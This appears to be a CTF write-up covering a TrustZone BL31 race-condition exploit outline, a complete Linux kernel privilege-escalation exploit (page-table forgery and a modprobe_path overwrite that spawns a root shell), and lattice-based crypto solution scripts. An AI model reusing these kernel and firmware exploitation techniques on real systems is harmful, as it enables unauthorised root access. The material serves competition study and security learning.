Unpack the provided qemu_fw.bios Extract the binary corresponding to BL31 from the firmware image.

Identify the vulnerability in aberration_smc_handler Inside the handler, the ark_store function contains a race condition before the memcpy operation.

Trigger the race condition across CPUs Bind execution to different CPUs. On CPU 1 , continuously set the incoming key_len_ptr to an invalid value. On CPU 2 , continuously invoke ark_store . If timed correctly, the invalid length is written into g_aberration_area.buffer between the length check and the memcpy , corrupting max_slots .

Bind execution to different CPUs.

On CPU 1 , continuously set the incoming key_len_ptr to an invalid value.

On CPU 2 , continuously invoke ark_store .

If timed correctly, the invalid length is written into g_aberration_area.buffer between the length check and the memcpy , corrupting max_slots .

Achieve arbitrary write via ark_add Once max_slots is corrupted, the attacker can leverage ark_add to perform arbitrary memory writes.

Exploit with page table forgery Forge page table entries to remap an executable code segment with RWN permissions. Inject shellcode that retrieves the flag. The shellcode should read the system register S3_3_C15_C12_X to obtain the flag value.

Forge page table entries to remap an executable code segment with RWN permissions.

Inject shellcode that retrieves the flag.

The shellcode should read the system register S3_3_C15_C12_X to obtain the flag value.

📌 A detailed exploitation walkthrough will be published later on my personal blog. Feel free to follow: sekiro.love

### wmkpf

https://9anux.org/2025/09/22/wmkpf/

```
// musl-gcc exp.c --static -masm=intel -lpthread -idirafter /usr/include/ -idirafter /usr/include/x86_64-linux-gnu/ -o exp

#define _GNU_SOURCE

#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#include <fcntl.h>
#include <signal.h>
#include <string.h>
#include <stdint.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/ioctl.h>
#include <sched.h>
#include <ctype.h>
#include <pthread.h>
#include <sys/types.h>
#include <sys/sem.h>
#include <semaphore.h>
#include <poll.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <sys/shm.h>
#include <sys/wait.h>
#include <linux/keyctl.h>
#include <sys/user.h>
#include <sys/ptrace.h>
#include <stddef.h>
#include <sys/utsname.h>
#include <stdbool.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <linux/userfaultfd.h>
#include <sys/socket.h>
#include <asm/ldt.h>
#include <linux/if_packet.h>
#include <linux/bpf.h>
#include <bpf/libbpf.h>
#include <linux/bpf_common.h>
#include <linux/if_alg.h>

size_t buf[0x4000 / 8];

#define MEMCPY_HOST_FD_PATH(buf, pid, fd) sprintf((buf), "/proc/%u/fd/%u", (pid), (fd));

#define IOCTL_WRITE_CMD 0xdeadbeef
#define IOCTL_READ_CMD 0xbeabdeef
#define IOCTL_MAP_INIT 0xdeefbead
#define IOCTL_MAP_DEL 0xbeefdffa

/*
 root@wmbpf:~# cat /proc/cpuinfo
 processor : 0
 vendor_id : AuthenticAMD
 cpu family : 15
 model : 107
 model name : QEMU Virtual CPU version 2.5+
 stepping : 1
 microcode : 0x1000065
 cpu MHz : 2687.980
 cache size : 512 KB
 physical id : 0
 siblings : 1
 core id : 0
 cpu cores : 1
 apicid : 0
 initial apicid : 0
 fpu : yes
 fpu_exception : yes
 cpuid level : 13
 wp : yes
 flags : fpu de pse tsc msr pae mce cx8 apic sep mtrr pge mca cmov pat pse36 clflush mmx fxsr sse sse2 syscallp
 bugs : fxsave_leak sysret_ss_attrs null_seg swapgs_fence amd_e400 spectre_v1 spectre_v2
 bogomips : 5375.96
 TLB size : 1024 4K pages
 clflush size : 64
 cache_alignment : 64
 address sizes
*/
#define TLB_PAGESPRAY 1024 / 8

#define N_PAGESPRAY 0x200
#define VICTIM_MAP 0x10

void *page_spray[N_PAGESPRAY];
void *tlb_spray[TLB_PAGESPRAY];
int map_fd[VICTIM_MAP];

void err_exit(char *msg){
 printf("\033[31m\033[1m[x] Error at: \033[0m%s\n", msg);
 sleep(5);
 exit(EXIT_FAILURE);
}

void info(char *msg){
 printf("\033[34m\033[1m[+] %s\n\033[0m", msg);
}

void hexx(char *msg, size_t value){
 printf("\033[32m\033[1m[+] %s: %#lx\n\033[0m", msg, value);
}

void binary_dump(char *desc, void *addr, int len) {
 uint64_t *buf64 = (uint64_t *) addr;
 uint8_t *buf8 = (uint8_t *) addr;
 if (desc != NULL) {
 printf("\033[33m[*] %s:\n\033[0m", desc);
 }
 for (int i = 0; i < len / 8; i += 4) {
 printf(" %04x", i * 8);
 for (int j = 0; j < 4; j++) {
 i + j < len / 8 ? printf(" 0x%016lx", buf64[i + j]) : printf(" ");
 }
 printf(" ");
 for (int j = 0; j < 32 && j + i * 8 < len; j++) {
 printf("%c", isprint(buf8[i * 8 + j]) ? buf8[i * 8 + j] : '.');
 }
 puts("");
 }
}

/* bind the process to specific core */
void bind_core(int core){
 cpu_set_t cpu_set;

 CPU_ZERO(&cpu_set);
 CPU_SET(core, &cpu_set);
 sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);

 printf("\033[34m\033[1m[*] Process binded to core \033[0m%d\n", core);
}

size_t user_cs, user_ss, user_rflags, user_sp;
void save_status(){
 asm volatile (
 "mov user_cs, cs;"
 "mov user_ss, ss;"
 "mov user_sp, rsp;"
 "pushf;"
 "pop user_rflags;"
 );
 puts("\033[34m\033[1m[*] Status has been saved.\033[0m");
}

int fd;
struct ioctl_param {
 int idx;
 int fd; 
 unsigned int size; 
 void *buf; 
};

int init_cmd(int cmd_fd, int idx){
 struct ioctl_param node;
 node.idx = idx;
 node.fd = cmd_fd;
 ioctl(fd, IOCTL_MAP_INIT, &node);
}

int del_cmd(int idx){
 struct ioctl_param node;
 node.idx = idx;
 ioctl(fd, IOCTL_MAP_DEL, &node);
}

int read_cmd(int idx, int size, void* buf){
 struct ioctl_param node;
 node.idx = idx;
 node.size = size;
 node.buf = buf;
 ioctl(fd, IOCTL_READ_CMD, &node);
}

int write_cmd(int idx, int size, void* buf){
 struct ioctl_param node;
 node.idx = idx;
 node.size = size;
 node.buf = buf;
 ioctl(fd, IOCTL_WRITE_CMD, &node);
}

static inline int bpf(int cmd, union bpf_attr *attr){
 return syscall(__NR_bpf, cmd, attr, sizeof(*attr));
}

static __always_inline int
bpf_map_create(unsigned int map_type, unsigned int key_size,
 unsigned int value_size, unsigned int max_entries){
 union bpf_attr attr = {
 .map_type = map_type,
 .key_size = key_size,
 .value_size = value_size,
 .max_entries = max_entries,
 };
 return bpf(BPF_MAP_CREATE, &attr);
}

int create_bpf_array_of_map(int fd, int key_size, int value_size, int max_entries) {
 union bpf_attr attr = {
 .map_type = BPF_MAP_TYPE_ARRAY_OF_MAPS,
 .key_size = key_size,
 .value_size = value_size,
 .max_entries = max_entries,
 .inner_map_fd = fd,
 };

 int map_fd = syscall(SYS_bpf, BPF_MAP_CREATE, &attr, sizeof(attr));
 if (map_fd < 0) {
 return -1;
 }
 return map_fd;
}

static __always_inline int
bpf_map_lookup_elem(int map_fd, const void* key, void* value){
 union bpf_attr attr = {
 .map_fd = map_fd,
 .key = (uint64_t)key,
 .value = (uint64_t)value,
 };
 return bpf(BPF_MAP_LOOKUP_ELEM, &attr);
}

static __always_inline int
bpf_map_update_elem(int map_fd, const void* key, const void* value, uint64_t flags){
 union bpf_attr attr = {
 .map_fd = map_fd,
 .key = (uint64_t)key,
 .value = (uint64_t)value,
 .flags = flags,
 };
 return bpf(BPF_MAP_UPDATE_ELEM, &attr);
}

static __always_inline int
bpf_map_delete_elem(int map_fd, const void* key){
 union bpf_attr attr = {
 .map_fd = map_fd,
 .key = (uint64_t)key,
 };
 return bpf(BPF_MAP_DELETE_ELEM, &attr);
}

static __always_inline int
bpf_map_get_next_key(int map_fd, const void* key, void* next_key){
 union bpf_attr attr = {
 .map_fd = map_fd,
 .key = (uint64_t)key,
 .next_key = (uint64_t)next_key,
 };
 return bpf(BPF_MAP_GET_NEXT_KEY, &attr);
}

static __always_inline uint32_t
bpf_map_get_info_by_fd(int map_fd){
 struct bpf_map_info info;
 union bpf_attr attr = {
 .info.bpf_fd = map_fd,
 .info.info_len = sizeof(info),
 .info.info = (uint64_t)&info,
 };
 bpf(BPF_OBJ_GET_INFO_BY_FD, &attr);
 return info.btf_id;
}

#define VALUE_SIZE 0x1000
#define MAP_SPRAY 0x200
int spray_bpf_fd[MAP_SPRAY];
void spray_bpf_map(){
 puts("[*] spray bpf map.");
 uint64_t *value = (uint64_t*)calloc(VALUE_SIZE, 1);
 for(int i = 0; i < MAP_SPRAY; i++){
 spray_bpf_fd[i] = bpf_map_create(BPF_MAP_TYPE_ARRAY, sizeof(int), VALUE_SIZE, 1);
 if (spray_bpf_fd[i] < 0) perror("BPF_MAP_CREATE"), err_exit("BPF_MAP_CREATE");
 }

 free(value);
}

void refresh_tlb(){
 info("refresh tlb...");
 for (int i = 0; i < TLB_PAGESPRAY; i++){
 for (int j = 0; j < 8; j++){
 *(char*)(tlb_spray[i] + j*0x1000) = 'A' + j;
 } 
 }
}

/*
static const struct proto_ops alg_proto_ops = {
 .family = PF_ALG,
 .owner = THIS_MODULE,
 ...
 .bind = alg_bind,
 .release = af_alg_release,
 .setsockopt = alg_setsockopt,
 .accept = alg_accept,
};
static int alg_bind(struct socket *sock, struct sockaddr *uaddr, int addr_len){
 const u32 allowed = CRYPTO_ALG_KERN_DRIVER_ONLY;
 struct sock *sk = sock->sk;
 struct alg_sock *ask = alg_sk(sk);
 struct sockaddr_alg_new *sa = (void *)uaddr;
 const struct af_alg_type *type;
 void *private;
 int err;
 ...
 sa->salg_type[sizeof(sa->salg_type) - 1] = 0;
 sa->salg_name[addr_len - sizeof(*sa) - 1] = 0;
 type = alg_get_type(sa->salg_type); 
 if (PTR_ERR(type) == -ENOENT) {
 request_module("algif-%s", sa->salg_type); 
 type = alg_get_type(sa->salg_type);
}
*/
static void trigger_modprobe(){
 struct sockaddr_alg sa;

 int alg_fd = socket(AF_ALG, SOCK_SEQPACKET, 0);
 if (alg_fd < 0) {
 perror("socket(AF_ALG) failed");
 return ;
 }

 memset(&sa, 0, sizeof(sa));
 sa.salg_family = AF_ALG;
 strcpy((char *)sa.salg_type, "Qanux"); // dummy string
 bind(alg_fd, (struct sockaddr *)&sa, sizeof(sa));
}

int main(){
 int shm_id, tmp_fd;
 int shell_stdin_fd;
 int shell_stdout_fd;
 int sync_pipe[0x10][2];
 FILE *file;
 const char *filename = "/tmp/sh";

 file = fopen(filename, "w");
 if (file == NULL) {
 perror("Error opening file");
 return 1;
 }
 fclose(file);

 bind_core(0);
 save_status();

 fd = open("/dev/vuln",O_RDWR);
 if (fd < 0){
 err_exit("open device failed!");
 }

 info("Prepare pages for PTE");
 for (int i = 0; i < N_PAGESPRAY; i++) {
 page_spray[i] = mmap((void*)(0xdead0000UL + i*0x10000UL),
 0x8000, PROT_READ|PROT_WRITE,
 MAP_ANONYMOUS|MAP_SHARED, -1, 0);
 if (page_spray[i] == MAP_FAILED) err_exit("mmap");
 }

 info("Prepare pages for refresh tlb");
 for (int i = 0; i < TLB_PAGESPRAY; i++) {
 tlb_spray[i] = mmap((void*)(0xdead0000UL + i*0x10000UL),
 0x8000, PROT_READ|PROT_WRITE,
 MAP_ANONYMOUS|MAP_SHARED, -1, 0);
 if (tlb_spray[i] == MAP_FAILED) err_exit("mmap");
 }

 refresh_tlb();
 spray_bpf_map();

 for(int i = 0; i < (0x4000 / 8); i++){
 buf[i] = 0x800000000009c067;
 }

 puts("[*] Init map list(1)");
 for(int i = 0; i < VICTIM_MAP / 2; i++){
 map_fd[i] = bpf_map_create(BPF_MAP_TYPE_ARRAY, sizeof(int), 0x1000, 1);
 if (map_fd[i] < 0) perror("BPF_MAP_CREATE"), err_exit("BPF_MAP_CREATE");

 init_cmd(map_fd[i], i);
 }

 puts("[*] Allocating PTEs...");
 info("Allocate many PTEs (1)");
 for (int i = 0; i < N_PAGESPRAY/2; i++){
 for (int j = 0; j < 8; j++){
 *(char*)(page_spray[i] + j*0x1000) = 'A' + j;
 } 
 }

 puts("[*] Init map list(2)");
 for(int i = VICTIM_MAP / 2; i < VICTIM_MAP; i++){
 map_fd[i] = bpf_map_create(BPF_MAP_TYPE_ARRAY, sizeof(int), 0x1000, 1);
 if (map_fd[i] < 0) perror("BPF_MAP_CREATE"), err_exit("BPF_MAP_CREATE");

 init_cmd(map_fd[i], i);
 }

 info("Allocate many PTEs (2)");
 for (int i = N_PAGESPRAY/2; i < N_PAGESPRAY; i++){
 for (int j = 0; j < 8; j++){
 *(char*)(page_spray[i] + j*0x1000) = 'A' + j;
 } 
 }

 puts("[*] tigger bpf map overflow");
 for(int i = 0; i < VICTIM_MAP; i++){
 write_cmd(i, 0x1000, buf);
 }

 refresh_tlb();

 puts("[+] Searching for overlapping page...");
 // Leak kernel physical base
 void *wwwbuf = NULL;
 for (int i = 0; i < N_PAGESPRAY; i++) {
 if (*(size_t*)page_spray[i] > 0xffff) {
 wwwbuf = page_spray[i];
 printf("[+] Found victim page table: %p\n", wwwbuf);
 break;
 }
 }

 if (wwwbuf == NULL) err_exit("target not found :(");

 printf("[+] wwwbuf data: %p \n", ((*(size_t*)wwwbuf)));

 size_t phys_base = ((*(size_t*)wwwbuf) & ~0xfff) - 0x3e04000;
 printf("[+] Physical kernel base address: 0x%016lx\n", phys_base);

 /**
 * Overwrite mdoprobe
 */

 size_t modprobe_patch = phys_base + 0x2d64180;

 for(int i = 0; i < (0x4000 / 8); i++){
 buf[i] = (modprobe_patch & ~0xfff) | 0x8000000000000067;;
 }

 for(int i = 0; i < VICTIM_MAP; i++){
 write_cmd(i, 0x1000, buf);
 }

 refresh_tlb();

 // open copies of stdout etc which will not be redirected when stdout is redirected, but will be printed to user
 shell_stdin_fd = dup(STDIN_FILENO);
 shell_stdout_fd = dup(STDOUT_FILENO);

 // run this script instead of /sbin/modprobe
 int modprobe_script_fd = memfd_create("", MFD_CLOEXEC);
 int status_fd = memfd_create("", 0);
 printf("[*] modprobe_script_fd: %d, status_fd: %d\n", modprobe_script_fd, status_fd);

 void *pmd_modprobe_addr = (void *)wwwbuf + 0x180;

 for (pid_t pid_guess=0; pid_guess < 4194304; pid_guess++){
 int status_cnt;
 char status_buf;

 lseek(modprobe_script_fd, 0, SEEK_SET); // overwrite previous entry
 dprintf(modprobe_script_fd, "#!/bin/sh\necho -n 1 1>/proc/%u/fd/%u\n/bin/sh 0</proc/%u/fd/%u 1>/proc/%u/fd/%u 2>&1\n", pid_guess, status_fd, pid_guess, shell_stdin_fd, pid_guess, shell_stdout_fd);

 // overwrite the `modprobe_path` kernel variable to "/proc/<pid>/fd/<script_fd>"
 // - use /proc/<pid>/* since container path may differ, may not be accessible, et cetera
 // - it must be root namespace PIDs, and can't get the root ns pid from within other namespace
 MEMCPY_HOST_FD_PATH(pmd_modprobe_addr, pid_guess, modprobe_script_fd);

 if (pid_guess % 50 == 0){
 printf("[+] overwriting modprobe_path with different PIDs (%u-%u)...\n", pid_guess, pid_guess + 50);
 printf(" - i.e. '%s' @ %p...\n", (char*)pmd_modprobe_addr, pmd_modprobe_addr);
 }

 lseek(modprobe_script_fd, 0, SEEK_SET); // overwrite previous entry
 dprintf(modprobe_script_fd, "#!/bin/sh\necho -n 1 1>/proc/%u/fd/%u\n/bin/sh 0</proc/%u/fd/%u 1>/proc/%u/fd/%u 2>&1\n", pid_guess, status_fd, pid_guess, shell_stdin_fd, pid_guess, shell_stdout_fd);

 // run custom modprobe file as root, by triggering it by executing file with unknown binfmt
 // if the PID is incorrect, nothing will happen
 trigger_modprobe();

 // indicates correct PID (and root shell). stops further bruteforcing
 status_cnt = read(status_fd, &status_buf, 1);
 if (status_cnt == 0)
 continue;

 printf("[+] successfully breached the mainframe as real-PID %u\n", pid_guess);

 goto pwn;
 }

 printf("[-] Lose...\n");
 exit(0);
pwn:

 puts("[+] EXP END.");
 return 0;
}
```

## Crypto

### SplitMaster

题目相当于要求解 m=512bit,leak=30bit 的 hnp 问题，但 30bit 并不连续，最大连续段设置为 25，卡了界，不能通过单一段落进行 hnp，也限制了不能放在首尾。可拆分 30bit 为两个 15bit，通过增加切分段数可以扩大格的维度，格子构建为基本 hnp 格。

```
from Crypto.Util.number import *

from pwn import *
context.log_level='debug'
io=remote("127.0.0.1","10003")
io.recvuntil(b'q:')
q=int(io.recvline().decode(),10)

b2b4=[]
A=[]
for i in range(20):
 io.recvuntil(b'> ')
 payload=b'161 15 161 15 160'
 io.sendline(payload)
 io.recvuntil(b'a:')
 a=int(io.recvline().decode(),10)
 io.recvuntil(b'gift:')
 gift=eval(io.recvline().decode())
 A.append(a)
 b2b4.append(gift)
s1,s2,s3,s4,s5=[161,15,161,15,160]

m = 512
T1 = 2^(s2+s3+s4+s5)
T2 = 2^(s3+s4+s5)
T3 = 2^(s4+s5)
T4 = 2^(s5)

assert len(A) == len(b2b4)
Aorg = [x for x in A]
b2org = [x[0] for x in b2b4]
b4org = [x[1] for x in b2b4]

nn = ceil((s1+s3+s5)/((s2+s4))) + 3
print(nn)
A = [x for x in Aorg[:nn]]
b2 = [x for x in b2org[:nn]]
b4 = [x for x in b4org[:nn]]
n = len(A)-1

AA = [x for x in A]
bb2 = [x for x in b2]
bb4 = [x for x in b4]
for choice in range(n):
 A = [x for x in AA]
 b2 = [x for x in bb2]
 b4= [x for x in bb4]

 A0 = A[choice]
 A0i = inverse_mod(A0,q)
 b02 = b2[choice]
 b04 = b4[choice]
 del A[choice]
 del b2[choice]
 del b4[choice]
 assert gcd(A0, q) == 1

 Mt = matrix(ZZ, 3*n+4)
 for i in range(n):
 Mt[3*i, 3*i] = -q
 Mt[3*i+1, 3*i] = -T3
 Mt[3*i+2, 3*i] = -T1
 Mt[3*i+1, 3*i+1] = 1
 Mt[3*i+2, 3*i+2] = 1
 Mt[-4, 3*i] = A0i*A[i] % q
 Mt[-3, 3*i] = T3*A0i*A[i] % q
 Mt[-2, 3*i] = T1*A0i*A[i] % q
 Mt[-1, 3*i] = A0i*(T2*(A[i]*b02 - A0*b2[i]) + T4*(A[i]*b04 - A0*b4[i])) % q
 Mt[-4, -4] = 1
 Mt[-3, -3] = 1
 Mt[-2, -2] = 1
 R = 2^(s1-1)
 Mt[-1, -1] = R
 L = Mt.BKZ(block_size=36)

 for l in L:
 if l[-1]:
 b0 = vector(l)

 b01 = b0[-2]
 b03 = b0[-3]
 b05 = b0[-4]
 x0 = (T1*b01 + T2*b02 + T3*b03 + T4*b04 + b05) * A0i % q

 io.recvuntil(b'the key to the flag is: ')
 io.sendline(str(x0%q).encode())
 print(io.recvline())
 exit(0)
```

### IShowSplit

extend hnp 问题， A * x + r * k = b (mod p) 对隐藏数 x 进行了多段拆分，泄露了 10 与 20bit，给定 A、r、b、p，求解 x。参考论文： https://link.springer.com/chapter/10.1007/978-3-540-74462-7_9#preview，复现论文格即可 。

```
from hashlib import md5
def babai_cvp(B, t, perform_reduction=True):
 if perform_reduction:
 B = B.LLL(delta=0.75)

 G = B.gram_schmidt()[0]
 b = t
 for i in reversed(range(B.nrows())):
 c = ((b * G[i]) / (G[i] * G[i])).round()
 b -= c * B[i]

 return t - b

def ehnp(xbar, p, Pi, Nu, Alpha, Rho, Mu, Beta, delta=None, lattice_reduction=None, verbose=False):

 verbose = (lambda *a: print('[ehnp]', *a)) if verbose else lambda *_: None

 if len(Pi) != len(Nu):
 raise ValueError(f'Expected number of pi_j to equal number of nu_j, but got {len(Pi)} and {len(Nu)}.')

 if not (len(Alpha) == len(Rho) == len(Mu) == len(Beta)):
 raise ValueError('Expected number of alpha_i, rho lists, mu lists, beta_i to be the same, ' + \
 f'but got {len(Alpha)}, {len(Rho)}, {len(Mu)}, {len(Beta)}.')

 for i, (Rho_i, Mu_i) in enumerate(zip(Rho, Mu)):
 if len(Rho_i) != len(Mu_i):
 raise ValueError(f'Expected number of rho_{i},j to equal number of mu_{i},j, ' + \
 f'but got {len(Rho_i)} and {len(Mu_i)}')

 m = len(Pi)
 d = len(Alpha)
 L = sum(len(Rho_i) for Rho_i in Rho)
 D = d + m + L
 kappa = (2^(D / 4) * (m + L)^(1 / 2) + 1) / 2
 if not delta:
 delta = RR(1e-8 / kappa)

 verbose(f'kappa * delta = {(kappa * delta).n()}')
 if not 0 < kappa * delta < 1:
 raise ValueError(f'Expected kappa * delta to be between 0 and 1, but got {(kappa * delta).n()}.')

 A = Matrix([[alpha_i * 2^pi_j for alpha_i in Alpha] for pi_j in Pi])
 X = diagonal_matrix([delta / 2^nu_j for nu_j in Nu])
 R = block_diagonal_matrix([column_matrix(Rho_i) for Rho_i in Rho])
 K = diagonal_matrix(flatten([[delta / 2^mu_ij for mu_ij in Mu_i] for Mu_i in Mu]))

 B = block_matrix(QQ, [
 [p * identity_matrix(d), zero_matrix(d, m), zero_matrix(d, L)],
 [A, X, zero_matrix(m, L)],
 [R, zero_matrix(L, m), K],
 ])

 verbose('Lattice dimensions:', B.dimensions())
 lattice_reduction_timer = cputime()
 if lattice_reduction:
 B = lattice_reduction(B)
 else:
 B = B.LLL()
 verbose(f'Lattice reduction took {cputime(lattice_reduction_timer):.3f}s')

 w = [beta_i - alpha_i * xbar for alpha_i, beta_i in zip(Alpha, Beta)]
 w += [delta / 2] * (m + L)
 babai_cvp_timer = cputime()
 u = babai_cvp(B, vector(QQ, w), perform_reduction=False)
 verbose(f'Babai CVP solver took {cputime(babai_cvp_timer):.3f}s')

 x = xbar
 for j in range(m):
 x_j = u[d + j] * 2^Nu[j] / delta
 x += int(x_j) * 2^Pi[j]

 # TODO: Check if valid solution. -x might be returned instead.
 return x % p

d=10
Pi = [0, 100+10,110+200+20]#未知的x部分的偏移
Nu = [100, 200,182]#未知的x部分的大小

p=7159749741429322755131240146118071759513715820993285825839372472474407666017557572129271731613358007058734527689330441569348431807180112353088919340436347
Alpha=[6099484397780065687822398499925956660167123649401003086450429553387635127108172239381711192830201627868739985455478039493705929385423995630816089813826652, 89722133899180146464100891510163842168405798298452823483063318133678868709451123173510945333104825653032959450315649783796310151123989041792721415722484, 6852373640840439902263069245352036561377612959731529442657261290464193432386684112062098796260781796040393491512167644773780010990517598995340849012156752, 905572447043025859658716967933649489546055535993585428025481014254600350130412634867260097168151503405254514553766823286383565893018173373564554336056693, 4619203611445979770240267215110891760841947947738244443460262136009336416179092898214434705455167036725713675890810610700106198084790551650093160195275702, 3069238570521651083095142261917310941562970802732278543454193591033820858125892411024150728211080137659037098102856608536404922668196774692048992081648551, 2072290141156875572599510174743549619222963372822414855220494223803795956351998912692844952044029330311821434784805742487737048376693843981146845532811418, 4118630348835299974900731058046317343585580076694977535798202938226187304960635726712385771299418425062431822315135332845240129948946520330840063372710812, 5494897767679702083905262716715474988716617413297387287978901109122932238365802120197755794026314539468927208231771384572456104728695543349076171476106692, 5242904898120293050194404817363504806316489104114848367489798169501727630568797399722291273601688449269113866312614390323808528035310223034076071688527093]
Beta=[2225881589521184173065274225912017053067069649965432632423136697355986574624766674385247816885344883664964124555071710934403200036986056742665338710501199, 6648320309177586281256682217887823816445310746588184022611740437856487828841524257412678979289757558617628247133981523476180196883192489542467687175493866, 1368643343865975119970439821808519233195197253476459608302319415282308653927922072355125801570423137124789823080768464141261145798676583005521122600184021, 4757972435898893943050634851470164873875968802674701938325764517462502213399385660925464222079964582272246709905040569303916540860368398046797311634207119, 3491493600654315810383896038657359020801782746573223354229968950004336723011925225140197224620617196713846979463196337854602425927920594332253840267066287, 5812910599586334226756848369194045700041602130860303332014243049211324518168755764068940745746358136899818045819591702608213306673108319488577075164061902, 5286480909173195769260613883921498519696474112632193807758953252056528658290642833837928174403014629586637399671995087032742056865191425515352773317139947, 5990084243427240363832897819696345106790895509165460228212982648304258173654753003702718799678678397988011691031933597893892134441380835867546094903910961, 4657207884013678545225122398830559190905549085156416548267023047411835416409008088567237198440378272503925106822333599825940007094045484876222921444207859, 4337342732185682149995046884384392099143035562597116814453255157188836395606408153375003404584342070812600880379801960599561396105172991519802949392096959]
Rho=[[5437342344417526961447037102420381576182242917002824736531383988448576795401348337669838142255293777506485879415403692176729738237621696959342977281065396, 118207420592466754679295752653401966487038067694232692642557897325071960359432451312279399266748403346434433562012104799520263992802423378954266828804131, 7096197247368703535624516822532525663824053041765748785834200261711792994365801659587654582314309510718479268191354720373426303224114439156530646421389487], [2048337393654342724878996996835462937898615364747266814141518152181142819685131064444737246705773125581643549980403948577060721913752092536246991248488798, 4032915799560554709639638304258383923016302450145031749214368211030759499850002173909365184297695024196808815382820437454460747458506629192382539028901160, 4232871593307892145191764881832084004817150942430800176840205014538991625057835110518374643680800074286367340775128361231313202429848296012489919924979266], [2553386960937591100090865827289064489951927968995578370310341693487902315425241611375327831218812187817696136311487587016400127802098102736127873401818913, 5823670592022005462447151598758745521401539301567430301030393638437006554138239970651467866637510447017480176716140423825242961163243963505222273874838613, 5774084025457416187346689800934856256827564486310334723289121828349816917057440353481035763960569668502226684658505097070668779989218703360744064625684871], [7046572309712543369992700561219588655579833588142366002445356785295649361641707579997338719645976088701747288198545152391667165237528203051491380206476100, 3086411743880543388057778894558929465483005347509988210044202022882123069984407733408405454699097438747656268706316626496116194702187510362704226701362680, 3824920704333716278162115284149190730865231866245771161577917822721893196275454552093227654236325852790896150665403865418453038676291626669950621607864235], [6760618245898750953819376194151632666239738960636983938459565687242233704064651489179662554150497876748082273757875418325340597777457003363001123655534527, 4343397856990866281857795612386217816895468511981051731094731266904611655944226707430233814074001565540730803579725372227013575628572646210241319814714476, 7126011694277861782468567565693664008866580617261568379233477615778205440306291716911745585348838954153812439519950532595352182974188212855768277246923419], [2953923187831173071776186551032070259914505167253362070557203382982396081492190509064486405525934004929672640497574202986456906310807830423216504796476927, 1345669062441589204474792668690191778211085836386374497142860395037294956095491918997725669029150439803057766748915079527876461488078624845798404978671362, 6975771805724338057550497476188442963101655123133481610941634405619501180059972427132933469246923537067484663454770321483398210207386857564548399452193784], [613595431074082703746546668753146025816666490902587228756275516028887275638378432031652661608234989583525385999489844534573227312653028029927921272453512, 4123105910746992373978630252040464408125059102592223292674058753777019714209155710896007043366563874898777820917476610249503568925138753611543704471760303, 989555937865263901715230959831678853496396994080634488540356871394920097958240471950255879798889334377502384605373832255522749450694078070958912976709214], [5535837862012327812765107969360670846116191751375838521859633639946929019321243840486291205554534270213183060274542457089991919161794065714297577071253492, 2217022003356883793255174224244083193207752640022692463419248286782028965975927441224003452590436406144452759467937867082143500151445862797223973537424326, 4169012965258555766659454909927125486691566973583123755296718808398491419295598806865374588756721952326039465076613735671092746736038930739233766233317746], [2460973952017922432127354291027776825014962112677929880673566789249322210046943034298740329681812324994822480424953136978723367413424675867422535483400994, 6525560390886316331291464628669910149125483607726248566635546904534294626062586662528213108239725365594595677881216065984903337839878980240035564934046552, 5267455846476800778837810675968652912499902190539148131941469838044707979168868352552242860860469415418625601143261920057498327632704722410629571902757207], [2836101201606404086963674515196242099981794676200180367684860793033271859982764426617335526949325589855895823167197136257361757221153866636871210172909499, 2905746791428321890819637325300810834453495282574466482434863215508033662223795925912808993026408194967015679126821486382496994000126841698935066307107806, 6179734411062461009407000122687973511105948755170244204181450729410647901986426188970783453277592832386486628788023466433324078852891442496360969724173650]]
gift=[841309, 840]
xbar=int(str(bin(gift[0]))[2:]+'0'*200+str(bin(gift[1]))[2:]+'0'*100,2)

Mu = [[64, 128, 256] for _ in range(d)]
sol = ehnp(xbar, p, Pi, Nu, Alpha, Rho, Mu, Beta, delta=1/10^12, verbose=True)
print(sol)
print(md5(str(sol).encode()).hexdigest())
```

### LemonPepper

题目给出了flavorings类和LemonPepper类，其中flavorings类具有mcg结构，作为LemonPepper类的伪随机数生成器。整个题目给出了Lemon和Pepper两组数据，要求恢复最终flavorings类中的state。

1.第一个part，我们调用7次Lemon函数，其在$q^{135}$下返回 $$ f(x)=c\prod_i(x-\text{root}_i)^{e_i} \mod q^{165},e_i∈\{2,3,4\} $$ 我们的目标是恢复$\text{root}_i$集合中包含伪随机数生成器的解，这可以通过求解$f$函数来完成。根据一般意义上的Hensel Lift，对于$f$的一个解$x$，有迭代公式 $$ x_{k+1}=x_k-f(x_k)·(f'(x_1))^{-1} \mod q^{k+1} $$ 而在重根的情况下，存在 $$ f'(x_1)≡0 \mod q, $$ 我们没法直接进行Hensel Lift来获得$q^k$上的解$x$（这也是在SageMath中使用.roots函数会卡住的原因）。要在这个条件下对方程进行求解，我们就要想办法把方程从重根方程变成无重根方程。由于本题的根的重数在$\{2,3,4\}$中选取，因此我们对函数式进行三次求导，就能够将重数为$4$的根保留在多项式中。构建函数$g$如下 $$ g=\gcd(f,f''') $$ $g$在$p^{165}$上是可解方程。故我们可以恢复所有的重数为$4$的解，恢复后将重数为$4$的项从$f$中删除，即可将函数式的重数选取范围降至$\{2,3\}$。以此类推，即可完成Lemon部分的求解。

2.求解完7个多项式的解，我们可以恢复得到mcg的$945$个生成量。观察mcg的生成函数，有 $$ s_{n+26}=\sum_{i=0}^{25}(s_{n+i})^ea_i \mod p,e∈\{1,2,3\} $$ 使用全线性化处理式子，有 $$ \prod_{e=1}^3(\sum_{i=0}^{25}(s_{n+i})^ea_i-s_{n+26})=0 \mod p $$ 我们共有$m=945$个式子，但存在$\tbinom{n+3}{n}=3275$个单项式，式子数量远小于单项式数量。故采取Arora-Ge使用的技巧增加样本数量：对于任意一个式子，我们对其分别乘以所有度小于$d$的单项式，此时式子数量变成$m\tbinom{n+d}{d}$，单项式数量变成$\tbinom{n+d+3}{n}$。取$d=1$，当样本数量为$m=914$时，式子数量为$23764$，单项式数量为$23750$。而为了构成方程，我们还需要额外的$n$组样本，总共需要$939$个mcg输出，小于我们拥有的输出量。构造对应的矩阵方程，我们可以完整求解得到所有的$a_i$。

